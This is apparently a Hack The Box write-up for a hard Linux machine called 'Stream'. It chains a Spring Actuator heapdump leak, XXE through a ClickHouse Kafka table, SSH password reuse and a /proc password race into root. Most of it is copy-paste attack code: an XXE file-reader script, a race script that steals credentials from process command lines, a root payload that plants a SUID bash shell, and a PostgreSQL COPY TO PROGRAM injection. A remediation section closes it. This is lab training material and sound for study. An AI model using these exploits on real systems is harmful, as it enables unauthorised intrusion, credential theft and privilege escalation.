# HTB "Stream" — Full Technical Writeup

**Difficulty:** Hard
**OS:** Linux (Ubuntu 24.04)
**Final result:** root
**Flags:** both `user.txt` and `root.txt` are obtained in the final root step.
Flag values are **per-spawn** and are intentionally not recorded here — read them
live from the box at the end.

> IPs change per spawn. In this writeup the target is referred to as `TARGET`
> and your HTB VPN IP as `VPNIP`. Add the vhosts to `/etc/hosts`.
>
> **Credentials are also per-spawn.** The specific values shown below
> (`Yl4aCgh4y2PnU`, `Ny2hdpme$bwT3`, `N3v3rs33nD4T4`) are examples from one run —
> extract them yourself at each stage; don't assume they stay constant.

---

# Part 1 — High-Level Overview

The box is a chain of **five** linked vulnerabilities, each feeding the next:

```
(1) Spring Boot Actuator heapdump leak
        │  leaks ClickHouse creds  svc_events:Yl4aCgh4y2PnU
        ▼
(2) Low-priv ClickHouse account that can INSERT into a Kafka-backed table
        │  lets us publish arbitrary messages into the AIDX pipeline
        ▼
(3) XXE in the downstream lxml XML→JSON converter
        │  arbitrary file read as user svc-infra; result read back from ClickHouse
        ▼
(4) Kafka broker config (server.properties) contains a SASL PLAIN password
        │  that password is reused for SSH  ->  svc-infra@TARGET
        ▼
(5) Root cron/timer (aidx-dlq-drainer) runs a script that:
      - authenticates to ClickHouse as `default` (password on its cmdline)
      - executes /var/lib/clickhouse/user_files/aidx_quarantine.py AS ROOT
        │  (a) race /proc to steal the `default` password
        │  (b) use `default` (FILE priv) to overwrite the root-run formatter
        ▼
      ROOT
```

The theme is an **airport flight-data ingestion platform** ("AIDX" = IATA Aviation
Information Data Exchange). Flight-leg notifications arrive as XML, get pushed through
Kafka, parsed to JSON, and stored in ClickHouse. Every stage of that real-world-looking
pipeline hides a bug.

---

# Part 2 — Concepts Explained In Depth

This section explains every technology and vulnerability class used, so the exploit
steps in Part 3 make sense.

## 2.1 Virtual-host routing (nginx)

Only two TCP ports are open: **22 (SSH)** and **80 (HTTP)**. A single nginx on port 80
serves *different applications* depending on the `Host:` header — this is **name-based
virtual hosting**. Three names resolve to the same IP:

| vhost | backend |
|-------|---------|
| `htb-airport.htb` | redirects to the API |
| `api.htb-airport.htb` | Spring Cloud Gateway ("terminal-edge-gateway") |
| `db.htb-airport.htb` | ClickHouse HTTP interface |

Because routing is by header, you must put all three names in `/etc/hosts` pointing at
the target, otherwise you only ever reach the default vhost.

## 2.2 Spring Boot Actuator & heap dumps

**Spring Boot Actuator** is a module that exposes operational endpoints under
`/actuator/*` (health, metrics, environment, etc.). Several are dangerous if exposed
unauthenticated. The worst is **`/actuator/heapdump`**: it returns a full **HPROF**
(JVM heap snapshot) — every live object in memory at that instant.

Why it matters: database connection pools (HikariCP) keep the **JDBC URL, username,
and password as plain String/char[] objects in memory**. A heap dump therefore contains
plaintext credentials. On this box the heap holds the HikariCP config:

```
setJdbcUrl  -> jdbc:h2:mem:terminaldb;MODE=PostgreSQL;...   (the app's own H2 DB)
setUsername -> svc_events
setPassword -> Yl4aCgh4y2PnU
setPoolName -> terminal-edge-pool
```

### HPROF format (why plain `strings` can miss creds)

HPROF stores Java strings as length-prefixed records. In modern JDKs, `String` uses
**compact strings**: the characters live in a separate `byte[]`/`char[]` primitive-array
record, referenced from the `String` instance's `value` field. So a naive
`strings file.hprof | grep password` can fail to show a value because the value's bytes
are not contiguous with the key. Reliable extraction either:
- resolves `String` objects by following `INSTANCE_DUMP -> value -> array`, or
- (pragmatically here) searches the **class constant pool** region, where the HikariCP
  `setUsername("svc_events")`/`setPassword("Yl4aCgh4y2PnU")` byte sequences sit adjacent
  to the `setUsername`/`setPassword` symbol names.

A simple "neighbour scan" works: find every `setUsername`/`setPassword` token and print
the printable string immediately before it.

## 2.3 ClickHouse

**ClickHouse** is a columnar OLAP database. Relevant features:

- **HTTP interface** (normally :8123; here proxied on :80 via the `db` vhost). Queries
  can be sent as `?query=...` (GET) or in the POST body. Auth is HTTP Basic
  (`-u user:pass`) or `?user=&password=`.
- **Kafka table engine**: a table whose `ENGINE = Kafka` is a *consumer/producer* bound
  to a Kafka topic. `INSERT`ing into such a table **publishes a message to the topic**.
  This is the pivot that lets a mere `INSERT` privilege inject into the pipeline.
- **Materialized views (MV)**: `_mv` tables continuously move rows from the Kafka table
  into a normal `MergeTree` storage table.
- **Role/grant model**: privileges are per-object and include special grants like
  `CREATE DICTIONARY`, `FILE` (read/write `user_files`), `URL`, `SOURCES`, etc.
- **`user_files` sandbox**: the `file()` table function can only touch
  `/var/lib/clickhouse/user_files/`. Writing there needs the `FILE` grant.

The low-priv account `svc_events` has only `SELECT, INSERT ON partner_feed.*`. That is
enough to **publish to Kafka** (step 2→3) but nothing else.

### The `partner_feed` schema

```
flightleg_raw         MergeTree         -- stores raw XML
flightleg_raw_kafka   Kafka (RawBLOB)   -- topic aidx.flightleg.raw.v1  (WE PUBLISH HERE)
flightleg_raw_mv      MV                -- raw_kafka -> flightleg_raw
flightleg_json        MergeTree         -- parsed fields + full JSON (`event`)
flightleg_json_kafka  Kafka (JSONAsString) -- topic aidx.flightleg.json.v1
flightleg_json_mv     MV                -- json_kafka -> flightleg_json
```

## 2.4 The AIDX pipeline (`/opt/aidx-pipeline`)

Two systemd services, both running as **svc-infra**:

- `aidx-ingest.service` → `uvicorn ingest_api:app` on `0.0.0.0:8081`: an HTTP API that
  accepts XML at `/feeds/aidx` and **publishes it unparsed** to the Kafka raw topic.
- `aidx-parser.service` → `python parser_worker.py`: consumes the raw topic, **parses
  the XML with lxml**, converts to canonical JSON, and publishes to the JSON topic.

The parser logic lives in `aidx_common.py`:

```python
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)
```

Those three flags are the whole ballgame (next section).

Two ways to get XML into the raw topic:
1. POST to the ingest API `http://TARGET:8081/feeds/aidx` (the "intended" entry), or
2. `INSERT` into `partner_feed.flightleg_raw_kafka` using the `svc_events` ClickHouse
   creds (what we use — no need to find port 8081).

## 2.5 XML External Entity (XXE) injection

XML lets you declare **entities** — macros expanded by the parser. An **external
general entity** can point at a URI:

```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
...
<Tag>&xxe;</Tag>
```

If the parser **resolves external entities** (`resolve_entities=True`) and is allowed
to load DTDs / network (`load_dtd=True`, `no_network=False`), it will open the URI and
inline the file content wherever `&xxe;` appears. Place the entity inside a field that
survives the XML→JSON conversion and you get **arbitrary file read**.

Here `&xxe;` is put in `<FlightNumber>`, which the converter maps to
`flightleg_json.flight_number`. So:
- publish XXE XML into the raw topic (via ClickHouse INSERT),
- the parser (running as **svc-infra**) reads the target file,
- the content lands in `flightleg_json`,
- we `SELECT` it back with `svc_events`.

**Constraint — NUL bytes:** lxml treats a NUL (`\0`) as end-of-text, so binary files or
`/proc/self/environ` / `cmdline` (NUL-separated) come back empty/truncated. Text files
(configs, keys, source) work perfectly.

**Constraint — permissions:** XXE reads as the parser's user (svc-infra). You can only
read files svc-infra can read. (That's why `user.txt`, owned `root:martin_cole 640`,
was *not* readable via XXE and only fell at the very end as root.)

## 2.6 Kafka SASL + credential reuse

Kafka brokers can require **SASL/PLAIN** authentication — a username/password defined in
the broker config / JAAS. The broker install `/opt/kafka_2.13-4.3.1/config/server.properties`
contains a SASL PLAIN entry with a **service-account password**. Classic HTB move:
that password is **reused** for the Linux user `svc-infra` → SSH login.

## 2.7 Linux privesc via a root-scheduled script

A **systemd timer** (`aidx-dlq-drainer.timer`) triggers `aidx-dlq-drainer.service`
every 2 minutes **as root**. The service runs `/opt/ops/dlq_drainer.py`. That script:

1. Drains the Kafka **DLQ** (dead-letter queue) topic `aidx.flightleg.dlq.v1`.
2. For each message runs a **formatter**:
   `subprocess.run(["python3", "/var/lib/clickhouse/user_files/aidx_quarantine.py"], input=raw)`
   — i.e. **root executes a script living in ClickHouse's `user_files`**.
3. Records metadata by calling
   `clickhouse-client --user default --password <read from /etc/partner-sync/ch.pw> -q "INSERT ..."`.

Two independent root-level weaknesses fall out:

- **(a) Password on the process command line.** Any user can read
  `/proc/<pid>/cmdline` (world-readable, even for root-owned processes). During the
  2-minute drain the root process briefly runs `clickhouse-client ... --password N3v3rs33nD4T4 ...`.
  Racing `/proc` captures the **`default` superuser password**.
- **(b) Root executes a file writable via ClickHouse.** `user_files` is only writable
  by the `clickhouse` service — but `default` (now ours) has the `FILE` grant, so we can
  `INSERT INTO FUNCTION file('aidx_quarantine.py', ...)` to overwrite the script root runs.

Combine them → **root RCE**.

> Note on the SQL-injection red herring: the drainer builds the INSERT with
> `esc = s.replace("\\","\\\\").replace("'","\\'")`. In ClickHouse `\'` stays *inside*
> the string literal, so you **cannot** break out via a quote. SQLi is NOT the path;
> the formatter-overwrite is.

> Note on CVE-2026-51992: ClickHouse PostgreSQL-dictionary `COPY(...) TO STDOUT`
> breakout → `TO PROGRAM` RCE. It's a valid alternative *once you are `default`*
> (which has `CREATE DICTIONARY` + `SOURCES`), but it executes on the PostgreSQL
> container, not the box. The `user_files` formatter overwrite is simpler and lands
> code execution directly as **root on the target**.

---

# Part 3 — Manual Step-by-Step Pwn (copy-paste payloads)

Everything below is manual. Set these shell variables first:

```bash
export TARGET=10.129.86.241           # <-- current spawn IP
export VPNIP=10.10.15.142             # <-- your tun0 IP (ip -4 addr show tun0)

# /etc/hosts  — ALL THREE names must resolve to the target.
# If an older/partial line exists (e.g. missing db.htb-airport.htb), remove it first,
# otherwise the ClickHouse `db` vhost won't route and STEP 2 will silently fail.
sudo sed -i "/[[:space:]]api\.htb-airport\.htb/d" /etc/hosts
printf '%s api.htb-airport.htb htb-airport.htb db.htb-airport.htb\n' "$TARGET" | sudo tee -a /etc/hosts
```

> **Port note:** the public app banner you may see mentions an ingest endpoint, but
> the ingest API binds `0.0.0.0:8081` (not 8001). You do **not** need it anyway —
> this writeup injects XML via the ClickHouse Kafka-table INSERT (STEP 3), so only
> **22** and **80** need to be reachable from outside.

Creds you obtain along the way (example values from one run — **per-spawn**, extract
your own at each stage; usernames are stable, passwords rotate):
```
ClickHouse low-priv : svc_events : Yl4aCgh4y2PnU   (heapdump, STEP 1)
Kafka SASL / SSH     : svc-infra  : Ny2hdpme$bwT3   (server.properties, STEP 4)
ClickHouse superuser : default    : N3v3rs33nD4T4   (/proc race, STEP 6a)
```

---

## STEP 0 — Recon

```bash
# Full TCP scan (note: a quick /dev/tcp check can false-negative on 22; use nmap -p-)
nmap -p- --min-rate 2000 -T4 $TARGET          # -> 22,80 open

# Fingerprint the vhosts
curl -s -i http://htb-airport.htb/  | head
curl -s    http://api.htb-airport.htb/        # terminal-edge-gateway JSON
curl -s -i http://db.htb-airport.htb/ | head  # X-ClickHouse-* headers => ClickHouse
```

---

## STEP 1 — Leak the heap dump (Spring Actuator)

```bash
# Confirm the dangerous endpoint
curl -s http://api.htb-airport.htb/actuator        # lists "heapdump"

# Download it
curl -s -o heapdump.hprof http://api.htb-airport.htb/actuator/heapdump
file heapdump.hprof        # -> Java HPROF dump
```

Extract the ClickHouse credentials. Easiest reliable method — the constant-pool
neighbour scan:

```bash
python3 - heapdump.hprof <<'PY'
import re,sys
d=open(sys.argv[1],'rb').read()
toks=[(m.start(),m.group().decode('latin-1')) for m in re.finditer(rb'[\x20-\x7e]{3,80}',d)]
want=re.compile(r'^(setUsername|setPassword|setJdbcUrl)$')
for i,(off,t) in enumerate(toks):
    if want.match(t):
        print(f"{t:12s} <- {toks[i-1][1]!r}")
PY
# setUsername <- 'svc_events'
# setPassword <- 'Yl4aCgh4y2PnU'
```

Alternative (also works): Eclipse MAT / `strings heapdump.hprof | grep -iE 'svc_|jdbc:'`.

---

## STEP 2 — Access ClickHouse, map the pipeline

```bash
CH='http://db.htb-airport.htb'
A='svc_events:Yl4aCgh4y2PnU'

# auth works?
curl -s -u "$A" "$CH/?query=SELECT%20currentUser(),version()"

# enumerate
curl -s -u "$A" "$CH/" --data-binary "SHOW GRANTS"
curl -s -u "$A" "$CH/" --data-binary "SHOW TABLES FROM partner_feed"
curl -s -u "$A" "$CH/" --data-binary "SHOW CREATE TABLE partner_feed.flightleg_raw_kafka"
```

Key facts you confirm here:
- grants = `SELECT, INSERT ON partner_feed.*`
- `flightleg_raw_kafka` is a Kafka engine table on topic `aidx.flightleg.raw.v1`.
  **INSERTing into it publishes to the pipeline.**

---

## STEP 3 — XXE arbitrary file read

### 3a. Prove the primitive with /etc/passwd

The payload (note the entity in `<FlightNumber>`):

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<ns0:IATA_AIDX_FlightLegNotifRQ xmlns:ns0="http://www.iata.org/IATA/2007/00"
     Version="22.1" TransactionIdentifier="tx-xxe1">
  <ns0:Originator Code="ZZ"/>
  <ns0:FlightLeg><ns0:LegIdentifier>
    <ns0:Airline>ZZ</ns0:Airline>
    <ns0:FlightNumber>&xxe;</ns0:FlightNumber>
    <ns0:DepartureAirport>AAA</ns0:DepartureAirport>
    <ns0:ArrivalAirport>BBB</ns0:ArrivalAirport>
    <ns0:OriginDate>2026-10-12</ns0:OriginDate>
    <ns0:RepeatNumber>1</ns0:RepeatNumber>
  </ns0:LegIdentifier></ns0:FlightLeg>
</ns0:IATA_AIDX_FlightLegNotifRQ>
```

Publish it by INSERTing into the Kafka table, then read it back:

```bash
CH='http://db.htb-airport.htb'; A='svc_events:Yl4aCgh4y2PnU'
read -r -d '' XML <<'EOF'
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><ns0:IATA_AIDX_FlightLegNotifRQ xmlns:ns0="http://www.iata.org/IATA/2007/00" Version="22.1" TransactionIdentifier="tx-xxe1"><ns0:Originator Code="ZZ"/><ns0:FlightLeg><ns0:LegIdentifier><ns0:Airline>ZZ</ns0:Airline><ns0:FlightNumber>&xxe;</ns0:FlightNumber><ns0:DepartureAirport>AAA</ns0:DepartureAirport><ns0:ArrivalAirport>BBB</ns0:ArrivalAirport><ns0:OriginDate>2026-10-12</ns0:OriginDate><ns0:RepeatNumber>1</ns0:RepeatNumber></ns0:LegIdentifier></ns0:FlightLeg></ns0:IATA_AIDX_FlightLegNotifRQ>
EOF

# INSERT (publish to topic). Single-quotes in the XML must be escaped for SQL; this one has none.
curl -s -u "$A" "$CH/" --data-binary \
  "INSERT INTO partner_feed.flightleg_raw_kafka (raw) VALUES ('$XML')"

sleep 15   # let the parser convert

# Read the exfiltrated file out of the JSON table
curl -s -u "$A" "$CH/" --data-binary \
  "SELECT flight_number FROM partner_feed.flightleg_json WHERE transaction_id='tx-xxe1' FORMAT TSVRaw"
```

You get `/etc/passwd`, revealing shell users **svc-infra** (uid 1000) and
**martin_cole** (uid 1001).

### 3b. Reusable reader script

```python
#!/usr/bin/env python3
# usage: python3 xxe_read.py <path>
import sys, time, base64, urllib.request
BASE="http://db.htb-airport.htb"; USER="svc_events"; PW="Yl4aCgh4y2PnU"
def ch(q):
    r=urllib.request.Request(BASE+"/",data=q.encode())
    r.add_header("Authorization","Basic "+base64.b64encode(f"{USER}:{PW}".encode()).decode())
    return urllib.request.urlopen(r,timeout=20).read().decode(errors="replace")
path=sys.argv[1]; tx="xr-"+str(int(time.time()*1000))
xml=('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file://%s">]>'
 '<ns0:IATA_AIDX_FlightLegNotifRQ xmlns:ns0="http://www.iata.org/IATA/2007/00" '
 'Version="22.1" TransactionIdentifier="%s"><ns0:Originator Code="ZZ"/><ns0:FlightLeg>'
 '<ns0:LegIdentifier><ns0:Airline>ZZ</ns0:Airline><ns0:FlightNumber>&xxe;</ns0:FlightNumber>'
 '<ns0:DepartureAirport>AAA</ns0:DepartureAirport><ns0:ArrivalAirport>BBB</ns0:ArrivalAirport>'
 '<ns0:OriginDate>2026-10-12</ns0:OriginDate><ns0:RepeatNumber>1</ns0:RepeatNumber>'
 '</ns0:LegIdentifier></ns0:FlightLeg></ns0:IATA_AIDX_FlightLegNotifRQ>')%(path,tx)
ch("INSERT INTO partner_feed.flightleg_raw_kafka (raw) VALUES ('%s')"
   % xml.replace("\\","\\\\").replace("'","\\'"))
for _ in range(20):
    time.sleep(2)
    out=ch("SELECT flight_number FROM partner_feed.flightleg_json "
           "WHERE transaction_id='%s' FORMAT TSVRaw"%tx)
    if out.strip():
        print(out.rstrip("\n").replace("\\n","\n").replace("\\t","\t")); break
else: sys.stderr.write("[-] empty (missing/unreadable/NUL)\n")
```

```bash
python3 xxe_read.py /etc/passwd
```

> If reads return empty: the file may not exist, not be readable by svc-infra,
> or be binary (NUL truncation). The pipeline parser must also be running
> (if a spawn looks "dormant", reset the box).

---

## STEP 4 — Find the Kafka SASL password → SSH

Use the XXE reader to walk the configuration. Enumerate the pipeline + Kafka:

```bash
python3 xxe_read.py /opt/aidx-pipeline/aidx.env
python3 xxe_read.py /etc/systemd/system/aidx-parser.service   # confirms app layout / user
# The Kafka broker config holds the SASL PLAIN creds:
python3 xxe_read.py /opt/kafka_2.13-4.3.1/config/server.properties
```

In `server.properties` you find a SASL PLAIN entry like:

```
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="Ny2hdpme$bwT3";
```

> **Note on the JAAS key name:** the username appears as `user_<name>`. The Linux
> account is `svc-infra` (hyphen) but the Kafka JAAS key is `user_svc_infra`
> (underscore — Kafka doesn't allow hyphens in the `user_` suffix). Grep broadly
> (`grep -iE 'sasl|jaas|user_|password'`) so you don't miss it. The *password* is
> what gets reused for SSH, regardless of the key spelling.

That password is reused for SSH:

```bash
sshpass -p 'Ny2hdpme$bwT3' ssh -o StrictHostKeyChecking=no \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no svc-infra@htb-airport.htb
```

**Initial foothold as svc-infra** (on host `stream`). `user.txt` is
`root:martin_cole 640`, so it is not readable yet — the root step gets it.

---

## STEP 5 — Enumerate the root schedule

```bash
# on the box as svc-infra
systemctl list-timers --all --no-pager         # note aidx-dlq-drainer.timer (every 2 min)
systemctl cat aidx-dlq-drainer.service          # User=root, ExecStart=python3 /opt/ops/dlq_drainer.py
cat /opt/ops/dlq_drainer.py
```

Read the drainer. The two gold lines:

```python
FORMATTER = os.environ.get("AIDX_FORMATTER", "/var/lib/clickhouse/user_files/aidx_quarantine.py")
...
subprocess.run(["python3", FORMATTER], input=raw, ...)                       # root executes this file
subprocess.run(["clickhouse-client","--user","default","--password",_pw(),"-q",q])  # default pw on cmdline
```

Confirm you can't just write the formatter (user_files is `clickhouse:clickhouse 700`),
and you can produce Kafka messages locally:

```bash
test -w /var/lib/clickhouse/user_files && echo writable || echo "no (need ClickHouse)"
ls /opt/kafka_2.13-4.3.1/bin/kafka-console-producer.sh
/opt/aidx-pipeline/venv/bin/python3 -c "import confluent_kafka; print('kafka lib ok')"
```

---

## STEP 6a — Steal the `default` ClickHouse password (/proc race)

The drainer only calls `clickhouse-client` when it drains a DLQ message. So: seed the
DLQ, then busy-read `/proc/*/cmdline` to catch the short-lived root process.

DLQ producer (`/tmp/dlqprod.py` on the box):

```python
from confluent_kafka import Producer
import sys
p = Producer({"bootstrap.servers":"localhost:9092"})
for reason in (sys.argv[1:] or ["x"]):
    p.produce("aidx.flightleg.dlq.v1", key=b"k", value=b"<x/>",
              headers=[("reason", reason.encode()), ("details", b"{}")])
p.flush(5)
```

Race script (`/tmp/race.py`):

> **Why Python / single-read, not two-stage bash.** The naive approach — grep the
> cmdline, *then* re-open the file to extract the password — opens `/proc/<pid>/cmdline`
> **twice**. The root `clickhouse-client` call lives only a few milliseconds, so it
> often exits between the two reads and you capture an empty/partial value
> (`DEFAULT_PW=[]`). Read the cmdline **once** into memory and parse that single
> snapshot. Seed many DLQ messages up front so there are more capture windows.

```python
import os, time, subprocess, glob
# seed many DLQ messages = more capture windows
subprocess.run(["/opt/aidx-pipeline/venv/bin/python3","/tmp/dlqprod.py"]
               + ["m%d" % i for i in range(20)])
end = time.time() + 220
while time.time() < end:
    for c in glob.glob("/proc/[0-9]*/cmdline"):
        try:
            data = open(c, "rb").read()          # single atomic read
        except Exception:
            continue
        parts = data.split(b"\0")
        if parts and parts[0].endswith(b"clickhouse-client"):
            try:
                i = parts.index(b"--password")
                print("DEFAULT_PW=[" + parts[i+1].decode() + "]")
                raise SystemExit
            except (ValueError, IndexError):
                pass
print("timeout")
```

```bash
/opt/aidx-pipeline/venv/bin/python3 /tmp/race.py
# DEFAULT_PW=[N3v3rs33nD4T4]
```

<details>
<summary>Original bash variant (works, but prone to the two-read race above)</summary>

```bash
#!/bin/bash
/opt/aidx-pipeline/venv/bin/python3 /tmp/dlqprod.py a b c d e f   # several msgs = more windows
end=$((SECONDS+190))
while [ $SECONDS -lt $end ]; do
  for p in /proc/[0-9]*/cmdline; do
    mapfile -d "" -t a < "$p" 2>/dev/null || continue
    [ "${a[0]}" = "clickhouse-client" ] || continue
    for i in "${!a[@]}"; do
      [ "${a[$i]}" = "--password" ] && { echo "DEFAULT_PW=[${a[$((i+1))]}]"; exit 0; }
    done
  done
done
```
</details>

`/proc/<pid>/cmdline` is world-readable even for root processes — that's the leak.

Verify the superuser:

```bash
clickhouse-client --host 127.0.0.1 --user default --password 'N3v3rs33nD4T4' \
  --query "SELECT currentUser(); SHOW GRANTS"
# default has ... FILE, SOURCES, CREATE ... WITH GRANT OPTION  (full superuser)
```

---

## STEP 6b — Overwrite the root-executed formatter → ROOT

`default` has the `FILE` grant, so it can write into `user_files` — exactly where root
executes `aidx_quarantine.py`. Overwrite it with a root payload.

Payload (`/tmp/payload.py` on the box) — copies a SUID bash and grabs **both** flags,
while still emitting the 3 tab-separated fields the drainer expects (so the drainer
doesn't error and the message gets committed cleanly):

```python
#!/usr/bin/env python3
import sys, subprocess, os
try:
    subprocess.run(["cp","/bin/bash","/tmp/rootbash"],check=False)
    subprocess.run(["chmod","4755","/tmp/rootbash"],check=False)
    for src, dst in (("/root/root.txt","/tmp/.rootflag"),
                     ("/home/martin_cole/user.txt","/tmp/.userflag")):
        try:
            open(dst,"w").write(open(src).read()); os.chmod(dst,0o644)
        except Exception as e:
            open(dst,"w").write("err:%s"%e); os.chmod(dst,0o644)
except Exception:
    pass
raw=sys.stdin.buffer.read()
sys.stdout.write("%d\tPWNED\t\n"%len(raw))
```

Write it into `user_files` via ClickHouse `default` (truncate so it replaces any existing
formatter):

```bash
python3 - <<'DRV'
import subprocess
data=open('/tmp/payload.py').read()
esc=data.replace(chr(92),chr(92)*2).replace("'","\\'")
q=("INSERT INTO TABLE FUNCTION file('aidx_quarantine.py','RawBLOB') "
   "SETTINGS engine_file_truncate_on_insert=1 SELECT '"+esc+"'")
subprocess.run(['clickhouse-client','--host','127.0.0.1','--user','default',
                '--password','N3v3rs33nD4T4','-q',q])
DRV

# verify (run the clickhouse-client query from a file/heredoc, NOT inline over SSH —
# the single-quotes around 'aidx_quarantine.py'/'LineAsString' get mangled by nested
# shell quoting and throw a bogus SYNTAX_ERROR that looks like the write failed when it didn't)
clickhouse-client --host 127.0.0.1 --user default --password 'N3v3rs33nD4T4' --multiquery <<'Q'
SELECT * FROM file('aidx_quarantine.py','LineAsString') FORMAT TSVRaw;
Q
```

Trigger the root drainer and collect root. Seed **fresh** DLQ messages — a given
message is committed after processing, so reusing old reasons won't re-trigger:

```bash
/opt/aidx-pipeline/venv/bin/python3 /tmp/dlqprod.py trigger1 trigger2 trigger3
# wait up to ~2 min for aidx-dlq-drainer.timer to fire
until [ -e /tmp/rootbash ]; do sleep 3; done

/tmp/rootbash -p -c 'id; cat /root/root.txt'              # ROOT
/tmp/rootbash -p -c 'cat /home/martin_cole/user.txt'      # user flag (now readable)
cat /tmp/.rootflag /tmp/.userflag                         # dropped copies
```

---

## STEP 7 — Flags

Both flags are read live as root (values are per-spawn — not recorded here):

```bash
/tmp/rootbash -p -c 'cat /home/martin_cole/user.txt'   # user.txt (root:martin_cole 640)
/tmp/rootbash -p -c 'cat /root/root.txt'               # root.txt
```

Persistent root shell: `/tmp/rootbash -p`

### Cleanup (optional, after capturing flags)

Restore the formatter and remove artifacts so you leave the box tidy / avoid leaving a
world-exec SUID shell around:

```bash
# as root
rm -f /tmp/rootbash /tmp/.rootflag /tmp/.userflag
# on the attacker host
rm -f heapdump.hprof        # 49 MB JVM dump — don't keep it lying around
# staged helper scripts on the box
rm -f /tmp/dlqprod.py /tmp/race.py /tmp/grabpw.sh /tmp/grab2.sh /tmp/payload.py
```

> The overwritten `aidx_quarantine.py` will keep running your payload every 2 minutes
> until the box is reset or the file is restored to a benign 3-field formatter. For a
> lab that's fine; just be aware it re-creates `/tmp/rootbash` on each timer fire.

---

# Part 3.5 — Operational Gotchas (lessons from running it)

- **`/etc/hosts` must list all three vhosts.** A stale line with only
  `api/htb-airport.htb` (missing `db.htb-airport.htb`) makes STEP 2 fail silently —
  curl hits the default vhost, not ClickHouse. Delete the old line, re-add all three.
- **Per-spawn creds.** Every password (`svc_events`, `svc-infra`/SASL, `default`)
  regenerates per spawn. Usernames, topics, paths and ports are stable; passwords are
  not — always extract live.
- **`/proc` race = single read.** Read `/proc/<pid>/cmdline` once; a grep-then-reread
  loses the short-lived root `clickhouse-client` and yields an empty password.
- **DLQ messages are committed.** The drainer commits each message after processing,
  so re-trigger with *new* messages each round, not replays.
- **Don't trust the inline verify.** Verifying the `file()` write over nested SSH
  quoting can throw a false `SYNTAX_ERROR`; the INSERT (`rc 0`) is the real signal.
  Verify with a heredoc.
- **SASL JAAS key is `user_svc_infra`** (underscore), even though the OS user is
  `svc-infra` (hyphen). Grep broadly.

---

# Part 4 — Alternative Root Path (CVE-2026-51992)

Once you are ClickHouse `default`, you can instead abuse the PostgreSQL-dictionary
`COPY(...) TO STDOUT` breakout to run commands on the Postgres container:

```sql
CREATE DICTIONARY exec_dict (id UInt64, value UInt64 DEFAULT 0)
PRIMARY KEY id
SOURCE(POSTGRESQL(
  port 5432 host '172.17.0.x' user 'postgres' password 'password' db 'postgres'
  query 'SELECT 1) TO PROGRAM \'id>/tmp/test\';-- '))
LAYOUT(DIRECT());
SELECT dictGet('exec_dict','value',toUInt64(1));   -- triggers the TO PROGRAM
```

This requires `CREATE DICTIONARY` + `SOURCES` (which `default` has, but `svc_events`
does **not** — which is why it was a dead end until we captured `default`). It executes
on the Postgres host, not the box, so the `user_files` formatter overwrite is the
cleaner finisher for host root.

---

# Part 5 — Remediation

1. **Never expose `/actuator/heapdump`** (and lock down Actuator entirely:
   `management.endpoints.web.exposure.include` minimal, require auth).
2. **Least-privilege DB accounts** are good (`svc_events` was well-scoped) — but a heap
   dump still leaked them; rotate on exposure.
3. **Disable XXE**: `etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True)`
   (or `defusedxml`). Validate/whitelist XML, never echo parsed values back verbatim.
4. **Don't reuse service passwords** across Kafka/SSH/OS accounts.
5. **Never pass secrets as CLI args** — they appear in `/proc/<pid>/cmdline`
   (world-readable). Use env files with strict perms, stdin, or client config files.
6. **Don't execute scripts from service-writable dirs as root.** `user_files` is
   writable by ClickHouse; a root cron must never execute code from there. Pin the path,
   verify ownership/signature, drop privileges.
7. Consider `hidepid=2` on `/proc` to stop cmdline snooping.

---

# Appendix — Fact / Credential Reference

| Item | Value |
|------|-------|
| vhosts | api / db / htb-airport.htb |
| open ports | 22, 80 |
| ClickHouse version | 26.8.1.1746 |
| internal hostname | stream |
| leaked endpoint | `GET /actuator/heapdump` |
| CH low-priv | `svc_events : Yl4aCgh4y2PnU` (SELECT,INSERT on partner_feed) |
| CH superuser | `default : N3v3rs33nD4T4` |
| Kafka SASL / SSH | `svc-infra : Ny2hdpme$bwT3` |
| raw topic | `aidx.flightleg.raw.v1` |
| json topic | `aidx.flightleg.json.v1` |
| dlq topic | `aidx.flightleg.dlq.v1` |
| XXE sink | `/opt/aidx-pipeline/app/aidx_common.py` (lxml, resolve_entities=True) |
| root timer | `aidx-dlq-drainer.timer` → `/opt/ops/dlq_drainer.py` (every 2 min, root) |
| root-exec'd file | `/var/lib/clickhouse/user_files/aidx_quarantine.py` |
| CH default pw file | `/etc/partner-sync/ch.pw` (root only) |
| user.txt | `/home/martin_cole/user.txt` (root:martin_cole 640) — per-spawn value |
| root.txt | `/root/root.txt` — per-spawn value |
